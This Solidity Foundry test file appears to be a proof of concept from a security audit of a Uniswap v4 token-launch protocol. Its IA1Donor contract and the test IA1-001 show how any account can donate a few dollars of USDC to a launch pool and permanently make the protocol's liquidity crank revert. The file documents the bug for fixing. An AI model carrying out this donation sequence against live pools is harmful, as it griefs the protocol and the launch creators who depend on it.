// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Vm} from "forge-std/Vm.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IPoolManager} from "v4-core/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "v4-core/interfaces/callback/IUnlockCallback.sol";
import {PoolKey} from "v4-core/types/PoolKey.sol";
import {Currency} from "v4-core/types/Currency.sol";
import {DeltaResolver} from "v4-periphery/src/base/DeltaResolver.sol";
import {IArgusV6LaneExecutor} from "../../src/interfaces/IArgusV6LaneExecutor.sol";
import {LaunchRecord, Lane} from "../../src/types/ArgusV6Types.sol";
import {FullLineUnitBase} from "../fullline/FullLineUnitBase.sol";

/// @notice IA-1 helper: any account donates to a v4 pool through `PoolManager.donate` (the launch hook's bits, 0x28CC,
///         carry no BEFORE_DONATE, so nothing gates it) and pays for it in the same unlock.
contract IA1Donor is IUnlockCallback {
    IPoolManager public immutable pm;

    constructor(IPoolManager pm_) {
        pm = pm_;
    }

    function donate(PoolKey calldata key, uint256 a0, uint256 a1) external {
        pm.unlock(abi.encode(key, a0, a1));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (PoolKey memory key, uint256 a0, uint256 a1) = abi.decode(data, (PoolKey, uint256, uint256));
        pm.donate(key, a0, a1, "");
        if (a0 != 0) _pay(key.currency0, a0);
        if (a1 != 0) _pay(key.currency1, a1);
        return "";
    }

    function _pay(Currency c, uint256 amount) internal {
        pm.sync(c);
        // forge-lint: disable-next-line(erc20-unchecked-transfer)
        IERC20(Currency.unwrap(c)).transfer(address(pm), amount);
        pm.settle();
    }
}

/// @notice IA-1 findings PoCs (docs/portal9/audit/IA1_FINDINGS.md). Each test PASSES while its bug exists
///         (IA_SCOPE §9.2). Fixture: the full line, unit environment (`FullLineUnitBase`: every contract real except
///         the lock vault, which these tests do not reach).
contract IA1FindingsTest is FullLineUnitBase {
    address constant GRIEFER = address(0x6B1EF);

    /// @dev A USDC launch (WALLET payout), past the snipe window, four rounds of public trading, reference settled.
    function _tradedLaunch() internal returns (address token) {
        (token,) = _launch(_params(CREATOR, USDC, _wallet(W)), CREATOR);
        _next(10);
        _tradeRounds(token, 4, 300e6);
    }

    /// @dev The quote the locker actually added in the `crankLiquidity` just run (`LiquidityAdded.quoteAdded`).
    function _quoteAdded(Vm.Log[] memory logs) internal view returns (uint256 q) {
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].emitter == executor && logs[i].topics[0] == IArgusV6LaneExecutor.LiquidityAdded.selector) {
                (,, q,,) = abi.decode(logs[i].data, (uint256, uint256, uint256, uint256, uint128));
            }
        }
    }

    // ================================================================ IA1-001
    /// @notice IA1-001: a donation to the launch pool, credited to the locker's position as fees, makes the PositionManager
    ///         delta of the add POSITIVE, so the locker's `SETTLE(currency, OPEN_DELTA, false)` reverts
    ///         `DeltaNotNegative`: every LIQUIDITY crank (and `crank(token)`) reverts instead of executing or skipping.
    ///         The donation is uncollectable (only the locker could collect, and it has no path), so it stays there.
    ///         Control: the same crank on the same state without the donation executes.
    function test_IA1_001_donationBricksLiquidityCrank() public {
        address token = _tradedLaunch();
        LaunchRecord memory r = portal.launches(token);
        (PoolKey memory key, bool q0) = _key(token);
        IArgusV6LaneExecutor ex = IArgusV6LaneExecutor(executor);

        // Control: K blocks on, the keeper's LIQUIDITY crank executes and adds `qAdd` quote.
        _next(10);
        uint256 snap = vm.snapshotState();
        vm.recordLogs();
        vm.prank(KEEPER, KEEPER);
        ex.crankLiquidity(token);
        uint256 qAdd = _quoteAdded(vm.getRecordedLogs());
        assertGt(qAdd, 0, "control: the LIQUIDITY crank executed and added quote");
        vm.revertToState(snap);

        // The griefer donates twice the quote that crank would have added (a few dollars), in the quote.
        uint256 d = 2 * qAdd;
        emit log_named_uint("liquidity crank quote leg (USDC raw)", qAdd);
        emit log_named_uint("donation (USDC raw)", d);
        emit log_named_uint("LIQUIDITY lane budget (USDC raw)", _escrow(token).laneBudget(Lane.LIQUIDITY));
        IA1Donor donor = new IA1Donor(pm);
        _give(USDC, address(donor), d);
        vm.prank(GRIEFER, GRIEFER);
        donor.donate(key, q0 ? d : 0, q0 ? 0 : d);

        uint256 budget0 = _escrow(token).laneBudget(Lane.LIQUIDITY);
        uint128 liq0 = posm.getPositionLiquidity(r.positionId);
        vm.prank(KEEPER, KEEPER);
        vm.expectRevert(abi.encodeWithSelector(DeltaResolver.DeltaNotNegative.selector, Currency.wrap(USDC)));
        ex.crankLiquidity(token);
        vm.prank(KEEPER, KEEPER);
        vm.expectRevert(abi.encodeWithSelector(DeltaResolver.DeltaNotNegative.selector, Currency.wrap(USDC)));
        ex.crank(token);

        // It persists: more public trading (the lane budget grows), later blocks, the crank still reverts.
        _tradeRounds(token, 4, 300e6);
        _next(10);
        assertGt(_escrow(token).laneBudget(Lane.LIQUIDITY), budget0, "the lane keeps filling");
        vm.prank(KEEPER, KEEPER);
        vm.expectRevert(abi.encodeWithSelector(DeltaResolver.DeltaNotNegative.selector, Currency.wrap(USDC)));
        ex.crankLiquidity(token);
        assertEq(posm.getPositionLiquidity(r.positionId), liq0, "the launch's own position can no longer grow");
    }
}
